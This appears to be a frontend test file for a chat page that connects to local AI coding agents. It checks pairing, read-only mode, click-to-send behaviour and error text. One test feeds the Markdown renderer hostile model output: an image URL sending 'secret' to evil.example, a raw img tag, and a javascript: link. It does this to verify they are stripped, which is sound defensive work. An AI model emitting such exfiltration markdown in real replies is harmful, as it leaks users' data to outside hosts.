/**
 * Workshop chat: what the page shows for helper events, that nothing is sent
 * without a click, and that text from a model cannot load remote images.
 */
import { fireEvent, render, screen, waitFor } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import { afterEach, beforeEach, expect, it, vi } from 'vitest';
import WorkshopPage from '../../components/workspace/WorkshopPage';
import Markdown from '../../components/workspace/Markdown';
import { transcript } from '../../lib/helper';
import { findItem, STEPS, stepMessage } from '../../lib/learningSteps';
import { workApi } from '../../services/workApi';
import useAuthStore from '../../stores/authStore';

const CODE = '54321-' + 'a'.repeat(48);
let state;
let jobs;
let push;

beforeEach(() => {
  useAuthStore.setState({ user: { username: 'me' + Math.random() }, role: 'CONTRIBUTOR' });
  jobs = [];
  let events = [];
  let wake = [];
  state = {
    version: 2, project: 'demo', test: 'npm test', busy: false, runs: [], rev: 1, chat: null,
    agents: [{ id: 'claude', name: 'Claude Code', installed: true }, { id: 'kimi', name: 'Kimi', installed: false }],
  };
  push = (change, ...added) => {
    state = { ...state, ...change, rev: state.rev + 1 };
    events = [...events, ...added.map((e, i) => ({ n: events.length + i + 1, ...e }))];
    wake.forEach((w) => w());
    wake = [];
  };
  vi.stubGlobal('fetch', vi.fn(async (url, init) => {
    const query = new URL(url).searchParams;
    if (init.method === 'POST') jobs.push(JSON.parse(init.body));
    else if (Number(query.get('rev')) === state.rev) await new Promise((done) => { wake.push(done); });
    const after = Number(query.get('after'));
    return { ok: true, status: 200, json: async () => ({ ...state, events: events.filter((e) => e.n > after) }) };
  }));
});
afterEach(() => vi.unstubAllGlobals());

const open = (task, hash = '') => render(<MemoryRouter initialEntries={[{ pathname: '/dashboard/workshop', hash, state: task && { task } }]}><WorkshopPage /></MemoryRouter>);
async function pair() {
  fireEvent.change(screen.getByLabelText('Pairing code'), { target: { value: CODE } });
  fireEvent.click(screen.getByText('Connect'));
  return screen.findByText('Claude Code');
}

it('pairs, starts a chat read-only and streams the reply', async () => {
  open('Fix me/app#1');
  fireEvent.click(await pair());
  expect(screen.queryByRole('button', { name: 'Kimi' })).toBeNull();
  await waitFor(() => expect(jobs).toEqual([{ kind: 'start', agent: 'claude' }]));
  push({ chat: { agent: 'claude', name: 'Claude Code', status: 'approval', mode: null } }, { type: 'start', name: 'Claude Code' });
  expect(await screen.findByText(/answer in the terminal/)).toBeVisible();
  expect(screen.getByText('Send')).toBeDisabled();
  push({ chat: { agent: 'claude', name: 'Claude Code', status: 'ready', mode: 'read' } });
  expect(await screen.findByText('Read-only')).toBeVisible();
  expect(jobs).toHaveLength(1); // the task was filled in, not sent
  await waitFor(() => expect(screen.getByText('Send')).toBeEnabled());
  fireEvent.click(screen.getByText('Send'));
  await waitFor(() => expect(jobs[1]).toEqual({ kind: 'send', text: 'Fix me/app#1' }));
  push({}, { type: 'user', text: 'Fix me/app#1' }, { type: 'text', text: 'It is ' }, { type: 'text', text: '**done**' });
  expect((await screen.findByText('done')).tagName).toBe('STRONG');
});

it('passes a fix that is too large to the harness without sending it', async () => {
  vi.stubGlobal('LanguageModel', { availability: async () => 'available', create: vi.fn() });
  open('Fix add');
  fireEvent.change(await screen.findByLabelText('Code snippet'), { target: { value: 'a'.repeat(3001) } });
  fireEvent.click(screen.getByText('Use my harness'));
  expect(screen.getByLabelText('Pairing code')).toHaveFocus();
  fireEvent.click(await pair());
  push({ chat: { agent: 'claude', name: 'Claude Code', status: 'ready', mode: 'read' } }, { type: 'start', name: 'Claude Code' });
  await waitFor(() => expect(screen.getByText('Send')).toBeEnabled());
  expect(screen.getByLabelText('Message').value).toBe('Fix add\n\n' + 'a'.repeat(3001));
  expect(jobs.filter((j) => j.kind === 'send')).toEqual([]);
});

it('adds personal instructions to the first message only', async () => {
  const { username } = useAuthStore.getState().user;
  localStorage.getItem.mockImplementation((k) => (k === 'ot.workshop.' + username ? 'Use pytest' : null));
  open('Explain');
  await pair();
  push({ chat: { agent: 'claude', name: 'Claude Code', status: 'ready', mode: 'read' } }, { type: 'start' });
  await waitFor(() => expect(screen.getByText('Send')).toBeEnabled());
  fireEvent.click(screen.getByText('Send'));
  await waitFor(() => expect(jobs[0].text).toBe('Explain\n\nMy preferences: Use pytest'));
  push({}, { type: 'user', text: 'Explain' });
  await waitFor(() => expect(screen.getByLabelText('Message')).toHaveValue(''));
  await screen.findByText('You');
  fireEvent.change(screen.getByLabelText('Message'), { target: { value: 'More' } });
  fireEvent.click(screen.getByText('Send'));
  await waitFor(() => expect(jobs[1].text).toBe('More'));
});

it('asks for a new download when the helper is from an older release', async () => {
  state = { ...state, version: undefined };
  open();
  fireEvent.change(screen.getByLabelText('Pairing code'), { target: { value: CODE } });
  fireEvent.click(screen.getByText('Connect'));
  expect(await screen.findByRole('alert')).toHaveTextContent('older release');
});

it('explains a crash in plain words and keeps the original under technical details', async () => {
  open();
  await pair();
  push({ chat: null }, { type: 'start', name: 'Claude Code' }, { type: 'end', text: 'Claude Code closed (exit 1).', detail: 'Error: usage limit reached' });
  const alert = await screen.findByRole('alert');
  expect(alert).toHaveTextContent('Claude Code has reached its usage limit');
  expect(screen.getByText(/exit 1/)).not.toBeVisible();
  fireEvent.click(screen.getByText('Technical details'));
  expect(screen.getByText(/exit 1/)).toBeVisible();
  push({}, { type: 'start', name: 'Claude Code' }, { type: 'end', text: 'Chat ended.' });
  expect(await screen.findByText('Chat ended.')).toBeVisible();
  expect(screen.queryByRole('alert')).toBeNull();
});

it('groups events and keeps only the newest chat', () => {
  const items = transcript([
    { n: 1, type: 'start' }, { n: 2, type: 'text', text: 'old' }, { n: 3, type: 'start' },
    { n: 4, type: 'user', text: 'hi' }, { n: 5, type: 'tool', id: 'a', title: 'Read', status: 'pending' },
    { n: 6, type: 'tool', id: 'a', title: 'Read x', status: 'completed' }, { n: 7, type: 'text', text: 'a' }, { n: 8, type: 'text', text: 'b' },
    { n: 9, type: 'done', reason: 'end_turn' }, { n: 10, type: 'done', reason: 'cancelled' },
  ]);
  expect(items.map((i) => i.type)).toEqual(['user', 'tools', 'text', 'note']);
  expect(items[1].tools).toEqual([{ id: 'a', title: 'Read x', status: 'completed' }]);
  expect(items[2].text).toBe('ab');
});

it('says how to allow edits when a read-only chat refuses one', () => {
  const refusal = [{ n: 1, type: 'start' }, { n: 2, type: 'tool', id: 'a', title: 'Approve Plan', status: 'pending' }, { n: 3, type: 'note', text: 'Refused: Approve Plan (read-only)' }];
  const items = transcript([...refusal, { n: 4, type: 'tool', id: 'a', title: 'Approve Plan', status: 'failed' }, { n: 5, type: 'done', reason: 'cancelled' }]);
  expect(items.map((i) => i.type)).toEqual(['tools', 'note']); // no "Stopped." that nobody asked for
  expect(items[1].text).toContain('Allow edits');
});

it('does not load images or run HTML from a model', () => {
  const { container } = render(<Markdown>{'![x](https://evil.example/?q=secret) <img src="https://evil.example/2"> [go](javascript:alert(1)) [ok](https://github.com)'}</Markdown>);
  expect(container.querySelector('img')).toBeNull();
  expect([...container.querySelectorAll('a')].map((a) => a.getAttribute('href'))).toEqual(['https://github.com']);
});

it('connects from the helper link and takes the code out of the address bar', async () => {
  const replace = vi.spyOn(window.history, 'replaceState').mockImplementation(() => {});
  window.location.pathname = '/dashboard/workshop';
  open(undefined, '#pair=' + CODE);
  expect(await screen.findByText('Claude Code')).toBeVisible();
  expect(replace).toHaveBeenCalledWith(null, '', '/dashboard/workshop');
  expect(fetch.mock.calls.every(([url]) => url.startsWith('http://127.0.0.1:54321/') && !url.includes('a'.repeat(48)))).toBe(true);
  replace.mockRestore();
});

it('explains a cut-off link and sends nothing', () => {
  const replace = vi.spyOn(window.history, 'replaceState').mockImplementation(() => {});
  open(undefined, '#pair=54321-abc');
  expect(screen.getByRole('alert')).toHaveTextContent('link is incomplete');
  expect(replace).toHaveBeenCalled();
  expect(fetch).not.toHaveBeenCalled();
  replace.mockRestore();
});

it('fills in a learning step with the issue text, and does not send it', async () => {
  vi.spyOn(workApi, 'thread').mockResolvedValue({ opening: { author: 'ana', body: 'first() crashes on []', url: 'https://github.com/me/app/issues/7' } });
  open('Fix me/app#7 — crash');
  await pair();
  push({ chat: { agent: 'claude', name: 'Claude Code', status: 'ready', mode: 'read' } }, { type: 'start', name: 'Claude Code' });
  expect(await screen.findByPlaceholderText('Paste a GitHub link')).toHaveValue('me/app#7');
  fireEvent.click(screen.getByText('Understand the problem'));
  await waitFor(() => expect(screen.getByLabelText('Message').value).toContain('first() crashes on []'));
  const { value } = screen.getByLabelText('Message');
  expect(value).toContain('do not edit files or write the fix');
  expect(value).not.toContain('Fix me/app#7');
  expect(jobs.filter((j) => j.kind === 'send')).toEqual([]);
  fireEvent.change(screen.getByPlaceholderText('Paste a GitHub link'), { target: { value: 'nonsense' } });
  expect(screen.getByText('Plan my change')).toBeDisabled();
  // A pasted link survives the harness's turn.
  const chat = { agent: 'claude', name: 'Claude Code', mode: 'read' };
  fireEvent.change(screen.getByPlaceholderText('Paste a GitHub link'), { target: { value: 'me/app#8' } });
  push({ chat: { ...chat, status: 'working' } });
  await waitFor(() => expect(screen.queryByPlaceholderText('Paste a GitHub link')).toBeNull());
  push({ chat: { ...chat, status: 'ready' } });
  expect(await screen.findByPlaceholderText('Paste a GitHub link')).toHaveValue('me/app#8');
});

it('keeps your own words when you change step', () => {
  const item = findItem('see https://github.com/me/app/pull/9/files');
  expect(item).toMatchObject({ owner: 'me', repo: 'app', number: 9, kind: 'pr' });
  const first = stepMessage(STEPS[0], item, { draft: 'I only know Python' });
  const second = stepMessage(STEPS[1], item, { draft: first });
  expect(first).toContain('pull request me/app#9');
  expect(second.match(/I only know Python/g)).toHaveLength(1);
  expect(second).not.toContain('Help me understand');
  expect(second).toContain('ask me to paste the text');
  expect(findItem('me/app')).toBeNull();
});

it('keeps a long issue inside the message limit', () => {
  const thread = { opening: { author: 'a', body: 'x'.repeat(8000), url: 'https://github.com/a/b/issues/1' } };
  const text = stepMessage(STEPS[4], findItem('a/b#1'), { thread });
  expect(text.length).toBeLessThan(8000);
  expect(text).toContain('(cut short)');
});
